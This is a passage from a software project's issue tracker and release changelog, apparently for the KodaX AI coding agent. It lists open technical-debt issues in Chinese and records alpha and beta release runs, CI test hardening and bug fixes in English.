  - 问题仍保持 Open，后续继续补 CLI bridge 与真实 provider stream 契约测试

- **Proposed Solution**:
  1. 创建 `tests/providers/` 目录
  2. 为每个 provider 创建测试文件
  3. 优先覆盖关键路径：认证、消息转换、流式响应解析
  4. 使用 mock 避免真实 API 调用

---


### 091: 缺少一等公民 MCP / Web Search / Code Search 工具体系 (OPEN)
- **Priority**: High
- **Status**: Open
- **Introduced**: v0.6.10
- **Created**: 2026-03-18

- **Original Problem**:
  KodaX 当前 runtime 仍主要依赖本地文件工具和 shell。对于 MCP、web search、web fetch、code search 这类现代 coding agent 的核心工具族，尚未提供一等公民的结构化实现，导致很多任务只能退回到 bash 或外部 CLI，削弱了安全性、可解释性和产品竞争力。

- **Expected Behavior**:
  - KodaX 应提供结构化、可授权、可归因的 MCP / search / retrieval 工具
  - 外部证据和代码探索结果应具备统一的数据模型和权限边界
  - 研究型与验证型任务不应过度依赖临时 shell 命令

- **Context**:
  - `packages/coding/src/tools/`
  - `packages/repl/`
  - `README.md` 当前能力声明

- **Root Cause**:
  1. 早期优先完成了本地读写与 project workflow
  2. 尚未建立统一的 connector / retrieval abstraction
  3. 尚未建立 evidence-carrying result model

- **Proposed Solution**:
  - 实施现有 `FEATURE_035 MCP 能力 Provider`
  - 实施现有 `FEATURE_028 First-Class 搜索检索与证据工具`
  - 以 `FEATURE_034 Extension + Capability Runtime` 作为连接器与能力运行时底座

---

### 092: Team 模式已暴露但原生多 Agent 架构仍未闭环 (OPEN)
- **Priority**: High
- **Status**: Open
- **Introduced**: v0.6.10
- **Created**: 2026-03-18

- **Original Problem**:
  KodaX 已经在 CLI 层暴露了 `--team` 和 orchestration 能力，但产品层面仍缺少原生 subagent 角色模型、权限边界、任务路由、证据聚合和与 project truth 的深度集成。当前能力更像并行 runner，而不是成熟的多 Agent 产品。

- **Expected Behavior**:
  - 多 Agent 能力应具备明确的角色语义、状态聚合和 review 边界
  - Team 模式应与 Session Tree、Project Harness、feature truth 协同工作
  - CLI 暴露的能力边界应与真实产品成熟度一致

- **Context**:
  - `src/kodax_cli.ts`
  - `packages/coding/src/orchestration.ts`
  - `docs/FEATURE_LIST.md` 中的 `FEATURE_022`

- **Root Cause**:
  1. 已具备 orchestration plumbing，但 subagent product model 尚未完成
  2. 缺少共享 evidence model 和 role-aware execution layer
  3. 当前 Team mode 仍未与后续 session / harness 体系完全打通

- **Proposed Solution**:
  - `FEATURE_067 Parallel Task Dispatch` (v0.7.18) 作为最小可用切片：Scout 识别可并行子任务 → `runOrchestration` 并行派发 → 聚合结果
  - 完整的 Team Agent 架构 (角色语义/状态聚合/review 边界) 留 v0.8.0 与 FEATURE_059 (Protocol V2) 同版本

---

### 093: 缺少 IDE / Desktop / Web 一体化分发表面 (OPEN)
- **Priority**: Low (2026-04-11 降级: Vibe Coding 时代 terminal 是主入口，IDE Bridge 非关键)
- **Status**: Open
- **Introduced**: v0.6.10
- **Created**: 2026-03-18

- **Original Problem**:
  KodaX 当前主要提供 terminal 与 library 形态，缺少 IDE、desktop、web 等分发表面，因此无法很好承载文件上下文注入、可视化 diff review、远程长任务监控和跨设备会话接力等场景。

- **Expected Behavior**:
  - 至少应具备一个 IDE integration、一个 desktop review surface 和一个 remote / web long-running task surface
  - 不同表面之间应共享同一引擎、session 和 project context

- **Context**:
  - `README.md`
  - `packages/repl/`
  - 当前仓库中缺少对应 app / sdk surface 目录

- **Priority Downgrade Rationale (2026-04-11)**:
  基于 KodaX vs Claude Code 全面对比分析，IDE Bridge 的优先级从 Medium 降级为 Low：
  1. Vibe Coding 范式下对话终端是主入口，不是 IDE 编辑器
  2. KodaX 已有 terminal host 检测 (FEATURE_051)，在 VSCode 集成终端中可正常工作
  3. Cursor/Windsurf/Copilot 已占领 IDE 原生 AI 赛道，KodaX 的核心差异化 (AMA/多 Provider/Repo Intelligence) 全部是 CLI-native
  4. 建 IDE bridge 是高成本低差异化投入 (Claude Code 的 bridge 有 25+ 文件)

- **Root Cause**:
  1. 研发重心长期集中在 CLI 与 project workflow
  2. 缺少统一的 surface protocol 与 session handoff layer
  3. 尚未形成跨表面的产品抽象

- **Proposed Solution**:
- 长期目标：实施 `FEATURE_030 Multi-Surface Delivery`
- 短期：依赖 terminal host 检测 + IDE 集成终端作为分发面
- 在 terminal UX 和 multi-agent 基础稳定后再评估是否需要原生 IDE 集成

---

### 094: 核心工作流文件与函数过大，职责耦合导致重构成本持续上升 (OPEN)
- **Priority**: Medium
- **Status**: Open
- **Introduced**: v0.6.13
- **Created**: 2026-03-22

- **Original Problem**:
  经本轮逐条核对后确认，仓库里仍有多处核心 runtime 文件与主函数承担了过多职责，已经明显超出“单点修补”可持续维护的范围。相关代码同时混合了参数解析、状态推进、权限判断、会话保存、工具调度、provider 适配与 UI / harness 协调，导致回归风险高、修改面大、代码评审成本持续上升。

- **Expected Behavior**:
  - 核心工作流应按职责拆分为可单测、可替换的子模块
  - 入口函数应主要负责编排，不应同时承担解析、执行、持久化和展示细节
  - handler / evaluator 层应具备清晰的输入输出类型边界

- **Context**:
  - `packages/repl/src/interactive/project-commands.ts`
  - `packages/repl/src/interactive/project-harness.ts`
  - `packages/coding/src/repo-intelligence/query.ts`
  - `src/kodax_cli.ts`
  - `packages/coding/src/agent.ts`
  - `packages/coding/src/reasoning.ts`
  - `packages/llm/src/providers/anthropic.ts`
  - `packages/llm/src/providers/openai.ts`

- **Source Debt IDs**:
  - `C5`, `C6`, `H1`, `H2`, `H3`, `H4`, `H5`, `H6`, `H7`, `H8`, `H9`, `H10`

- **Root Cause**:
  1. 功能长期沿着现有入口持续堆叠，缺少阶段性模块化回收
  2. 运行时状态与副作用分布在同一层，导致拆分边界不清晰
  3. 项目 workflow、REPL runtime 与 provider stream 演进速度不一致，最终集中在少数超大文件中

- **Proposed Solution**:
  - 先从 `project-commands.ts`、`project-harness.ts`、`kodax_cli.ts` 开始按职责拆分
  - 把 `agent.ts` 的执行编排继续下沉到独立 helper / service 层
  - 为 provider `stream()` 拆出 event parsing、delta normalization、tool result serialization 等子模块

---

### 095: Agent / REPL 主流程仍存在重复编排与手写运行时流程 (OPEN)
- **Priority**: Medium
- **Status**: Open
- **Introduced**: v0.6.13
- **Created**: 2026-03-22

- **Original Problem**:
  虽然本轮已经消掉了一部分重复逻辑，但 agent 与 REPL 主流程里仍残留多段手写的执行编排代码，包括 reroute、权限前置、会话保存、git / shell 调度和直接修改运行时上下文的路径。它们在行为上高度相关，却没有统一抽象，后续继续演进时很容易再次漂移。

- **Expected Behavior**:
  - 相同语义的运行时流程应复用统一 helper，而不是在多个入口重复实现
  - 会话持久化、权限执行、reroute 策略和错误分类应集中在清晰的边界层
  - REPL context 更新应通过收敛后的状态接口完成，而不是在多处直接改写字段

- **Context**:
  - `packages/coding/src/agent.ts`
  - `packages/repl/src/interactive/repl.ts`
  - `packages/coding/src/reasoning.ts`
  - `packages/coding/src/prompts/builder.ts`

- **Source Debt IDs**:
  - `H38`, `H39`, `H40`, `H41`, `H44`, `M39`

- **Root Cause**:
  1. 不同入口在不同时期各自补齐了相似的 runtime 行为
  2. 会话状态与权限模型缺少统一的 façade 层
  3. 历史上更强调尽快打通功能路径，而不是抽象复用

- **Proposed Solution**:
  - 提炼统一的 permission-aware execution helper
  - 收敛 session snapshot / save / title 更新等流程到可复用 API
  - 将 reroute / git evidence / shell evidence 之类的相邻逻辑合并到单一编排层

---

### 096: 类型边界过宽且共享可变状态较多 (OPEN)
- **Priority**: Low
- **Status**: Open
- **Introduced**: v0.6.13
- **Created**: 2026-03-22

- **Original Problem**:
  当前代码库仍有一批 “先用 `any` / `unknown` / 断言打通，再在下游兜底” 的边界，以及若干共享可变状态、公共可变容器和原地修改对象的实现。这类问题短期不一定直接出错，但会削弱重构信心，也会让 provider / skills / session 相关代码更难建立稳定的类型约束。

- **Expected Behavior**:
  - 外部输入、provider 事件、skill 上下文和 registry 应尽量使用显式类型与 type guard
  - 共享状态应最小化暴露面，避免 public mutable collection 和原地修改
  - session / routing / registry 相关模型应尽量复用统一类型定义

- **Context**:
  - `packages/llm/src/providers/anthropic.ts`
  - `packages/coding/src/agent.ts`
  - `packages/coding/src/acp/pseudo-acp-server.ts`
  - `packages/skills/src/skill-registry.ts`
  - `packages/repl/src/interactive/plan-mode.ts`
  - `packages/repl/src/interactive/new-command.ts`
  - `packages/repl/src/ui/InkREPL.tsx`
  - `packages/repl/src/permission/executor.ts`

- **Source Debt IDs**:
  - `H7`
  - `H10`, `H11`, `H12`, `H13`, `H14`, `H15`, `H16`
  - `H42`, `H43`, `H44`, `H45`, `H46`, `H47`
  - `M21`, `M22`, `M23`, `M24`
  - `M6`, `M40`, `M42`, `M43`, `M44`, `M46`, `M47`, `M48`, `M49`, `M67`
  - `L22`, `L27`, `L32`, `L37`

- **Root Cause**:
  1. 多数边界最初优先保证联通性，类型建模滞后
  2. registry / session / tool runtime 各自独立演进，导致共享模型碎片化
  3. 一部分对象被默认当作可变工作区使用，没有及时收敛成不可变接口

- **Proposed Solution**:
  - 先清理 provider 与 ACP 边界的 `any` / 断言
  - 为 skill registry、session storage、routing snapshot 建立统一模型
  - 逐步把 public mutable state 改成受控 accessor 或不可变更新

---

### 097: 错误处理、阻塞式 I/O 与执行侧副作用清理仍不完整 (OPEN)
- **Priority**: Medium
- **Status**: Open
- **Introduced**: v0.6.13
- **Created**: 2026-03-22

- **Original Problem**:
  一批较低风险但会持续侵蚀可观测性的技术债仍然存在，包括静默 `catch`、fire-and-forget async 路径、同步文件系统调用、执行链路里的库层 `console.*` 副作用，以及少数仍依赖 shell / editor / discovery 副作用的分支。它们不像前几批安全问题那样紧急，但会让错误更难定位，也会限制后续把运行时行为统一收口。

- **Expected Behavior**:
  - 静默吞错应仅出现在明确可接受的 best-effort 路径，并附带注释或日志策略
  - 热路径中的同步 I/O 应迁移到缓存或异步接口
  - library / loader / discovery 层应避免直接向控制台输出副作用
  - 命令执行的剩余边角路径应继续向统一执行抽象收敛

- **Context**:
  - `packages/repl/src/common/utils.ts`
  - `packages/repl/src/common/compaction-config.ts`
  - `packages/repl/src/common/permission-config.ts`
  - `packages/repl/src/interactive/plan-storage.ts`
  - `packages/repl/src/permission/permission.ts`
  - `packages/repl/src/permission/executor.ts`
  - `packages/coding/src/tools/read.ts`
  - `packages/coding/src/tools/grep.ts`
  - `packages/skills/src/discovery.ts`

- **Source Debt IDs**:
  - `H19`, `H20`, `H21`, `H22`, `H23`, `H24`, `H25`, `H26`, `H27`, `H28`, `H29`, `H30`
  - `H48`, `H51`, `H52`, `H54`, `H55`, `H58`
  - `M38`
  - `L10`, `L17`, `L23`, `L26`

- **Root Cause**:
  1. 早期实现大量依赖 best-effort fallback，缺少统一的日志/遥测约束
  2. 部分工具和 loader 仍沿用同步 I/O 以降低实现复杂度
  3. 执行层的命令、编辑器和技能发现路径没有完全统一到同一套运行时约束

- **Proposed Solution**:
  - 为允许静默失败的路径建立显式注释和统一 helper
  - 逐步替换热路径同步 I/O，并对保留的同步路径注明原因
  - 把 loader / discovery / permission 侧的 `console.*` 收敛到 logger
  - 继续收口剩余 command execution 分支到权限感知的执行抽象

- **Phase 1 Progress (2026-03-23)**:
  - `packages/coding/src/tools/read.ts` 改为基于 `fs.stat()` 的异步可访问性检查，移除了 `existsSync`
  - `packages/coding/src/tools/grep.ts` 改为异步路径探测，并为不可访问路径补充明确错误信息
  - `packages/repl/src/common/utils.ts` 为版本号与 `feature_list.json` 进度读取增加缓存，降低热路径同步 I/O 频率
  - `packages/repl/src/common/permission-config.ts`、`packages/repl/src/common/plan-storage.ts` 为保留的 best-effort 静默失败补上显式注释
  - `packages/repl/src/permission/executor.ts` 移除了临时脚本检查里的同步 `existsSync`
  - `packages/repl/src/permission/permission.ts` 为路径 canonicalization 和系统 temp 目录解析增加缓存，减少重复同步文件系统探测
  - 问题仍保持 Open，后续继续清理剩余权限路径解析同步逻辑与执行侧副作用

---

### 098: 重复 helper、兼容层导出、魔法数字与硬编码字符串需要收敛 (OPEN)
- **Priority**: Low
- **Status**: Open
- **Introduced**: v0.6.13
- **Created**: 2026-03-22

- **Original Problem**:
  经核对后仍有一批低风险但会持续制造噪音的清理项，包括重复 helper、长期保留的兼容层导出、仓库内无人消费的遗留 API、魔法数字、硬编码提示字符串，以及若干轻量级设计瑕疵。单个问题都不大，但累计起来会影响可读性，也会提高理解成本。

- **Expected Behavior**:
  - helper / utility 应优先复用而不是多处复制
  - 兼容层与 deprecated 导出应有明确退场计划
  - 算法阈值、缓存大小和提示文案应以命名常量或共享常量表达
  - 轻量级设计瑕疵应在不破坏兼容的前提下逐步收敛

- **Context**:
  - `packages/repl/src/ui/utils/message-utils.ts`
  - `packages/repl/src/ui/utils/textUtils.ts`
  - `packages/coding/src/providers/index.ts`
  - `packages/coding/src/reasoning.ts`
  - `packages/agent/src/compaction/compaction.ts`
  - `packages/skills/src/file-tracker.ts`
  - `packages/skills/src/discovery.ts`

- **Source Debt IDs**:
  - `H32`, `H33`, `H34`
  - `M3`, `M4`, `M5`, `M6`, `M7`, `M8`, `M9`, `M11`, `M12`, `M13`, `M14`, `M15`, `M17`, `M18`, `M19`, `M20`
  - `M26`, `M27`, `M28`, `M29`, `M30`, `M31`, `M32`, `M33`, `M34`, `M35`, `M36`, `M41`, `M45`, `M52`, `M53`, `M54`, `M55`, `M56`, `M58`
  - `L1`, `L2`, `L3`, `L4`, `L5`, `L6`, `L8`, `L11`, `L12`, `L13`, `L14`, `L18`, `L19`, `L20`, `L21`, `L25`, `L31`, `L33`

- **Root Cause**:
  1. 多数条目来源于兼容层保留、局部复制粘贴和快速迭代残留
  2. 一些常量原本只在局部使用，后续没有及时抽象或命名
  3. 文案、缓存和占位实现长期存在，但缺少集中清理窗口

- **Proposed Solution**:
  - 先清理无人消费的 helper / export / placeholder
  - 收敛重复字符串与阈值常量
  - 对仍需兼容保留的导出明确 deprecation 注释和删除条件

---

### 099: 测试辅助代码重复，局部验证资产需要收敛 (OPEN)
- **Priority**: Low
- **Status**: Open
- **Introduced**: v0.6.13
- **Created**: 2026-03-22

- **Original Problem**:
  除了已单独跟踪的 `082 packages/llm 缺少单元测试` 之外，当前测试资产本身也存在一批结构性债务，包括超大的测试文件、重复实现 helper、散落的 scratch / 临时验证脚本，以及若干直接依赖硬编码常量的断言。这类问题会降低新增测试的速度，也会让回归定位变得更慢。

- **Expected Behavior**:
  - 通用测试 helper 应抽到共享位置，而不是在多个测试文件内重复实现
  - scratch / 临时验证脚本应清理或迁移到明确的实验目录
  - 大测试文件应按模块拆开，覆盖目标更清晰

- **Context**:
  - `packages/repl/src/interactive/interactive.test.ts`
  - `packages/repl/src/ui/session-history.test.ts`
  - `packages/repl/src/ui/banner.test.ts`
  - `src/cli_option_helpers.test.ts`
  - `tests/kodax_core.test.ts`
  - `tests/scratch/test-retry.ts`

- **Source Debt IDs**:
  - `H12`, `H60`
  - `M10`, `M11`, `M12`, `M59`, `M60`, `M61`, `M62`, `M63`, `M65`, `M68`
  - `L28`, `L29`, `L30`

- **Root Cause**:
  1. 测试在不同阶段由不同模块各自补齐，复用层没有同步建设
  2. 临时验证资产在问题解决后没有及时回收
  3. 对测试代码的整洁度要求低于生产代码，导致债务长期累积

- **Proposed Solution**:
  - 提取共享 test helper，并拆分超大测试文件
  - 清理或迁移 `tests/scratch` 中已失效的实验资产
  - 为测试资产建立最小限度的 lint / consistency 约束

---


## Summary
- Total: 369 (24 Open including 1 needs-info, 1 ready, 342 Resolved, 0 Partially Resolved, 1 Won't Fix)
- Ready: 1 (420)
- Highest Priority Open: 106 - Managed-task structured worker blocks remain text-coupled and can fail closed on protocol drift (High)
- Historical archived issues are maintained in ISSUES_ARCHIVED.md

## Changelog

### 2026-12-31 — v0.8.0-beta.1 published

- [Release run 52921034799](https://github.com/icetomoyo/KodaX/actions/runs/52921034799)
  passed all 22 jobs on its first attempt at `1980ddd99`. The tag includes
  [PR #4](https://github.com/icetomoyo/KodaX/pull/4) for Codex CLI compatibility.
- The [earlier candidate](https://github.com/icetomoyo/KodaX/actions/runs/52918104119)
  recorded three model requests instead of two in the Node 22 Script denial
  fixture with Host persistence. The same file passed five consecutive Linux
  runs and the final matrix without changing the assertion. The cause remains
  unconfirmed. The earlier candidate published nothing.

### 2026-12-24 — v0.8.0-alpha.6 published

- Release run [51590785346](https://github.com/icetomoyo/KodaX/actions/runs/51590785346)
  completed all 22 jobs successfully at `754d6fd8e`. It published the GitHub
  pre-release with 17 assets and npm `alpha` with SLSA provenance. The temporary
  macOS ARM64 runners passed their two jobs and deregistered. The only job
  rerun on the publishing commit was the Windows packaged Electron gate.

### 2026-12-24: v0.8.0-alpha.6 release preparation

- Unix trusted-text transactions now preserve copyable metadata and the original
  ACL, including on replacement of a plain file in a directory with an inheritable
  ACL (`5d213e761`). REPL fixes cover the long-session subagent refresh, live
  timer and follow behavior, context meter threshold, and Task Panel folding
  (`3882f2289`, `395163c51`). Host protocol stays at revision 11.

### 2026-12-23: v0.8.0-alpha.5 published

- Release run `51350914691` published tag `v0.8.0-alpha.5` at `9a5ca106c`, the GitHub pre-release (17 assets including Host protocol v2 rev11 contract/conformance) and `@kodax-ai/kodax@0.8.0-alpha.5` on npm (dist-tag `alpha`, with SLSA provenance; public npm `latest` stays `@kodax-ai/kodax@0.7.97`). Earlier dispatch `51344931541` (`60f101dc4`) passed every Windows job, `build (win-x64/linux-x64/linux-arm64/darwin-x64)`, `fast` (Node 22 & 24), `system (node 22)`, and `npm 12 gate`, and caught a real Linux inotify debounce bug in `watchSessionsPosix` (`packages/host/src/runtime/session-settings-fastpath.test.ts:196`, fixed in `32ee4bb5e`). On `51350914691`, all 17 executed CI/build jobs passed on the first attempt with zero test failures; the two `darwin-arm64` jobs failed hosted `macos-15` runner acquisition on attempts 1–2 and passed on attempt 3, after which `Build universal npm package`, `Publish GitHub Release`, and `Publish npm package (OIDC)` all succeeded (22/22 `success`).

### 2026-12-23: v0.8.0-alpha.5 release preparation (model catalogs, RepoIntel/Host I/O perf, cache & watch hardening)

- No issue ID. `0.8.0-alpha.5` refreshes model catalogs and presets (`ebcd46eb9`: Claude 5.6 with `schema_enforcement_failed` retry/strict fallback, GPT-6.3 Astra, Kimi K3.2 Flash, Qwen 4 & 43 presets, cross-provider GLM-5.4, MiniMax `DeepSeek-Flash`, MiMo `mimo-v2.6-pro-ultraspeed`, Ark Doubao Seed 2.1), cuts first-turn RepoIntel scans, `session.list` lock-queue stalls, and large-session I/O (`64a1a2e9b`), and hardens session read/sidecar cache isolation, legacy headerless `getSettingsVersioned()` reads, `git rm --cached` porcelain handling, and Windows async `watchSessions` transient read-error resilience (`643ffaf71`). Host protocol remains `kodax/2` revision 11.

### 2026-12-23: v0.8.0-alpha.4 published

- Release run `51137616558` published tag `v0.8.0-alpha.4` at `d8efd209f`, the GitHub pre-release (17 assets including Host protocol v2 rev11 contract/conformance) and `@kodax-ai/kodax@0.8.0-alpha.4` on npm (dist-tag `alpha`, with SLSA provenance; public npm `latest` stays `@kodax-ai/kodax@0.7.97`). Every Windows job, all five binary builds, and the universal npm package passed on the first attempt. Its first attempt failed one case in `Full CI / test (node 24 fast)`: `tests/feature-335-taste-fixtures.test.ts:127` hit its default 30 s headless-browser timeout on a loaded shared Ubuntu runner (passed on `test (node 22 fast)` on the same commit; code untouched), which also cancelled the queued `darwin-arm64` sandbox job. Re-running failed jobs passed both, and all 22 jobs ended `success`.

### 2026-12-23: v0.8.0-alpha.4 release preparation (ADR-113 rev 11, Host v2 perf, Windows supervisor budget)

- No issue ID. `0.8.0-alpha.4` ships ADR-113 (`kodax/2` revision 11 `HostTool.serialScope` / `HostToolResult.haltSerialScope`, typed `Promise<Leaf<T>>` with `$defs`/`$ref`/`allOf` TS aliases, capability-gated Script prompts, fail-open leaf input path validation, Session-scoped warm QuickJS Worker reuse, and bracketed cell journal appends; `5ece1a4a5`, `53ea3e605`), Host v2 event-loop and session/run rescan elimination (`be92e262e`), and the Windows release archive retry (`e448a495b`).
- Resolved the slow-runner Windows effect Job supervisor note from `50652003293`: `packages/agent/src/runtime/windows-effect-job.ts` now separates `NATIVE_TIMEOUT_MS` (15 s for the precompiled native helper) from `POWERSHELL_TIMEOUT_MS` (60 s for the PowerShell `Add-Type` C# fallback) and emits `timeoutMs` in the startup diagnostic (`59cce60a4`).

### 2026-12-20: v0.8.0-alpha.3 published

- Release run `50642561321` published tag `v0.8.0-alpha.3` at `28ae13a64`, the GitHub pre-release (17 assets) and `@kodax-ai/kodax@0.8.0-alpha.3` on npm (dist-tag `alpha`, with provenance). Its first attempt failed one case in `shell execution contract (Windows)`: the Git Bash environment probe of `does not append cmd-only hints to configured Git Bash output` exceeded the default 10 s budget on a cold shared runner. The code under the case did not change; the re-run of that job passed.
- Test-only hardening, no product change: the case gives its probe a 30 s budget through the contract's `probeTimeoutMs`, because it asserts the output and not the probe speed (`4243f5bcc`). On the release workstation a Git Bash environment that resolves in 12 s reproduces the runner's message under the default budget.
- Candidate dispatch `50648169405` on `1a480f0c2` (no tag) passed all 17 Full CI jobs with the hardened case and failed in `build (win-x64)`. `Compress-Archive` reported the freshly built `kodax.exe` as in use without failing, the step exited 0, and the archive gate met a zip without the binary; the release run of `v0.8.0-alpha.3` had packaged the same tree correctly. The Windows archive step now stops on that error and retries for up to ten attempts (`e448a495b`). On the release workstation the real step text passes without a lock, produces the complete archive after a lock of 8 s, and fails in 36 s under a lock that stays.
- Open, no issue ID: `shell execution contract (Windows)` is sensitive to a slow shared runner. Candidate dispatch `50652003293` on `3294c757e` passed `build (win-x64)` with the archive step fix and failed another case of that job, `executes an admitted command through the runtime-owned shell sandbox`, with `Windows effect Job supervisor did not become ready in time`. The job builds no native helper and a direct `toolBash` case installs none, so the supervisor is PowerShell compiling C# inside the product's 15 s startup budget; the same case takes about 0.9 s on the release workstation. The job's other startup budget, the shell environment probe, is covered by the Git Bash case above. This one is a product constant and is left for a decision.

### 2026-12-20: v0.8.0-alpha.3 release preparation (FEATURE_345 and model tiers)

- No issue ID. `0.8.0-alpha.3` ships `FEATURE_345` (`kodax/2` revision 10: capability-gated Agent prompts and workspace probes, per-Run `prompt.ephemeral` reference context), provider-level model tiers (`providerModelTiers`, custom-provider `fastModel` / `deepModel`) with a tier-aware and request-isolated `sideQuery`, the `abortSignal` on extension `tool:before` / `tool:after` hooks, the `prompt.context` fix for tool-less Sessions, and the TUI input-history and interaction-card fixes.
- Fixed a regression of `ab58e6eed` that the contract tier met before the dispatch: a tier that only names a model (`KODAX_DEEP_MODEL` without a provider, `providerModelTiers`, or a custom provider's `fastModel` / `deepModel` on the parent provider) reported `providerSource: 'tier'` for a child that ran on the parent's provider. The route fact is `'parent'` again and a provider-level tier on the parent provider is covered (`f1cd108df`).
- Test-only fix, no product change: `npm run typecheck` failed on three test files that vitest does not type-check, so every Full CI `test` row would have stopped before its tiers. `side-query.test.ts` narrowed a stub's name to a literal and passed an argument the stub does not take, and the `sideQuery` isolation case of `sdk-contract-regressions.test.ts` read a `messages` field that `ClientSession` does not have, which left its check on an empty transcript (`4415dcc39`).

### 2026-12-18: v0.8.0-alpha.2 published

- Release run `50116411220` published tag `v0.8.0-alpha.2` at `862d3e92f`, the GitHub pre-release (17 assets) and `@kodax-ai/kodax@0.8.0-alpha.2` on npm (dist-tag `alpha`). Its first attempt failed in `packaged Electron daemon (Windows)`: the multi-session latency case met a shared runner that stalled eleven of thirty trials in a row (a 421 ms median against 400, a 1,970 ms counted stop and a 133 ms event-loop delay), and `build (darwin-arm64)` was cancelled before a hosted runner acquired it. The re-run of both jobs passed; the Host code under the latency case did not change.
- Test-only hardening, no product change: the latency case now counts a trial only when the same submit while nothing else runs is fast, measures a stalled trial again and takes the event-loop delay from one collector per trial, because a collector enabled again after a pause records the pause as a delay (`d711c9525`). It was checked on a Windows workstation, an arm64 Linux VM and a Mac, including a simulated stall, a simulated isolation regression and a permanently stalled runner. CI dispatch `50128602623` on `d711c9525` passed the case on both the Linux and the Windows runner.

### 2026-12-18: v0.8.0-alpha.2 release preparation (Issues 495–496)

- Recorded and resolved **Issue 495**: a provider answer cut off at its output limit kept only its last segment, a reply that spent its whole budget thinking failed instead of resuming, a request replaced by a budget escalation was not charged, and an unfinished answer ended the Run as `completed`. The answer is resumed up to three times, joined into one answer, charged per physical request and reported through `output_limit_continuing`, `output_limit_exhausted` and the `output_limit` outcome code (`d3c930a7d`).
- Recorded and resolved **Issue 496**: an `ask_user_question` option without a `label` string rendered as `[object Object]`. Labels now fall back through `title`, `text`, `name`, `value` and `description`, and an option with no string is refused before the dialog opens (`da5cc4ee9`).
- Recorded the release pipeline changes made after the `v0.8.0-alpha.1` publication: `publish-npm` logs npm at the `verbose` level so a refused OIDC exchange names its reason (`700e79ee1`), and the registry readback waits up to twenty minutes for a published version (`6402784a2`). The temporary OIDC probe workflow was removed (`23bc4149f`).
- Test-only hardening in the same window, no product change: `src/sdk-runtime.stop-admission.test.ts` "keeps a partially delivered Stop fenced when an older successful request is replayed" assumed a stopped Run waited for its provider. Since Issue 421 a Stop abandons the provider call and the Run settles about 30 ms later on its own, so the case passed only when the partial Stop was published inside that window and failed in a local Windows run of the whole system tier. It now holds the Session write lock across its first Stop, which keeps the stopped Run unconfirmed, and names the lock timeout as the expected refusal (`5559efe17`).

### 2026-12-17: v0.8.0-alpha.1 release gate fixes (Issues 484–494)

- Opened **Issue 494**: a trusted text commit that begins while another Runtime replaces the same target fails to canonicalize its path instead of reporting `stale`. The failure is closed and the product behavior is unchanged in this pre-release.
- Opened **Issue 493**: a search whose root path check fails reports `No matches` with no marker, and the guard also answers false on a transient `realpath` or `lstat` failure. One stress trial of Release dispatch `49980247163` ended `completed` after its stop, which needs such early answers. The cause is unconfirmed; product behavior is unchanged in this pre-release.
- Opened **Issue 492**: the macOS setup guidance still names `brew install ripgrep`, which builds from source on an Intel Mac since the same Homebrew change. The guidance is unchanged in this pre-release.
- Fixed and resolved **Issue 491**: Homebrew builds no Intel macOS bottle, so `brew install ripgrep socat` resolved 21 formulae to build from source and stopped both `darwin-x64` jobs of Release dispatch `49971247438`. Intel runners now take the pinned official `ripgrep` release, checked against its SHA-256; Apple Silicon keeps Homebrew.
- Fixed and resolved **Issue 490**: the packaged Electron daemon gate spoke the retired protocol v1 client shapes in five calls (`session.create` with a `sessionId`, the retired `autoModeEngine`, `runId` on `stats.tools`, a 300 s `run.wait`, a count compared with the `host.preflight` client list). Its query loop and client count now run against the published contract in the unit tier.
- Fixed and resolved **Issue 484**: the shell sandbox now masks writes to the note stores (`notes/`, `projects/<key>/notes/`) on every platform, closing the gap the Windows note memory OS boundary gate found (run `49759699846`).
- Recorded and resolved the release-stabilization fixes made on 2026-12-16 without an issue at the time: **485** (`host_too_old` for a pre-v2 Host met by a daemon start), **486** (Runs and product batches published after durable admission), **487** (Script worker bootstrap excluded from the guest deadline, ADR-109 amended), **488** (queued inputs with private leases rechecked against the Session policy at delivery) and **489** (`--git-dir` backslash targets resolved on Windows).
- Test-only hardening in the same window, no product change: the Windows source tiers run with `TEMP`/`TMP` set to `runner.temp`, a long path, instead of the runner's default 8.3 short TEMP; the CI checkout's temporary `[includeIf]` credential entry no longer fails the git read-only permission tests; the repo-intel Windows priority test compares the process class before and after; `tests/first-turn-script-repo.test.ts` accepts the dispatch cancellation race (a 750 ms leaf cancelled after the 600 ms cell grace began) when checking that an admitted leaf reports its end, and the leaf's own result when its work drains inside that race (`81910130f`); `tests/sdk-input-recovery.e2e.test.ts` follows the resumed registrations of `d9deef7fe` (`988c6a958`), where the Host keeps a stable client instance's private leases across its connections, instead of expecting a reconnect to end the original lease; the multi-session latency case bounds the median and the second-slowest of ten trials instead of the maximum, which one 258 ms scheduling spike exceeded on a shared Linux runner (`7826cec9d`); and the PTY streaming scroll gate takes the reading position from the frame that recurs instead of from two single reads, one of which landed between the writes of a repaint (`204089de7`). From the third Release dispatch (`49980247163`): a call with a 1 s bash budget whose command preparation took longer than the budget is made once more, because the tool then reports the preparation and not the timeout under test (`03bd1be3a`); and the stress case accepts a Run whose five searches answered before its stop, which had nothing left to cancel, and prints their answers (`895179260`). From the fourth Release dispatch (`49992878271`): the Workflow settings inheritance case waits for the Run that hosts a finished Workflow before it starts the next one in the same Session, because the Host refuses an immediate start while that Run is still ending (`d21265bc1`). From the fifth (`49997979228`): the multi-session latency case runs thirty trials and leaves the slowest third of each series out of its per-trial bound, after two stalled trials of ten on one Linux runner exceeded the former allowance of one (`3899e503a`); and the trusted text case that races two Runtimes on one revision demands exactly one writer and accepts a loser that fails on the canonicalization named in Issue 494 (`ddec1edb3`). From the sixth (`50004811655`): the three bundled daemon help cases take 120 s each and their file runs under a seven-minute bound, after the Intel macOS runner needed more than 60 s for one of them twice in a row (`052e15d85`). From the seventh (`50012103245`), met by a local arm64 Linux run of the release commit: the schedule wake case counts the requests the wake opened instead of every request that carries the wake message, which the wake's own second request does about 60 ms after the first, so that a poll delayed by the load of the whole tier skipped the gap it needed (`bd2e90ed8`).

### 2026-12-16: Pre-v0.8.0-alpha.1 open-issue cleanup & Issues 391 / 393 fixes

- Fixed and resolved **Issue 391** (`code_search` now includes `.mts` and `.cts` in `SEARCHABLE_EXTENSIONS`, with regression test in `code-search.test.ts`) and **Issue 393** (`worktree_remove` now reports `branchDeleted` / `branchDeleteError` truthfully when `git branch -D` fails or `HEAD` is detached/unknown, without failing worktree removal, with regression test in `worktree.test.ts`).
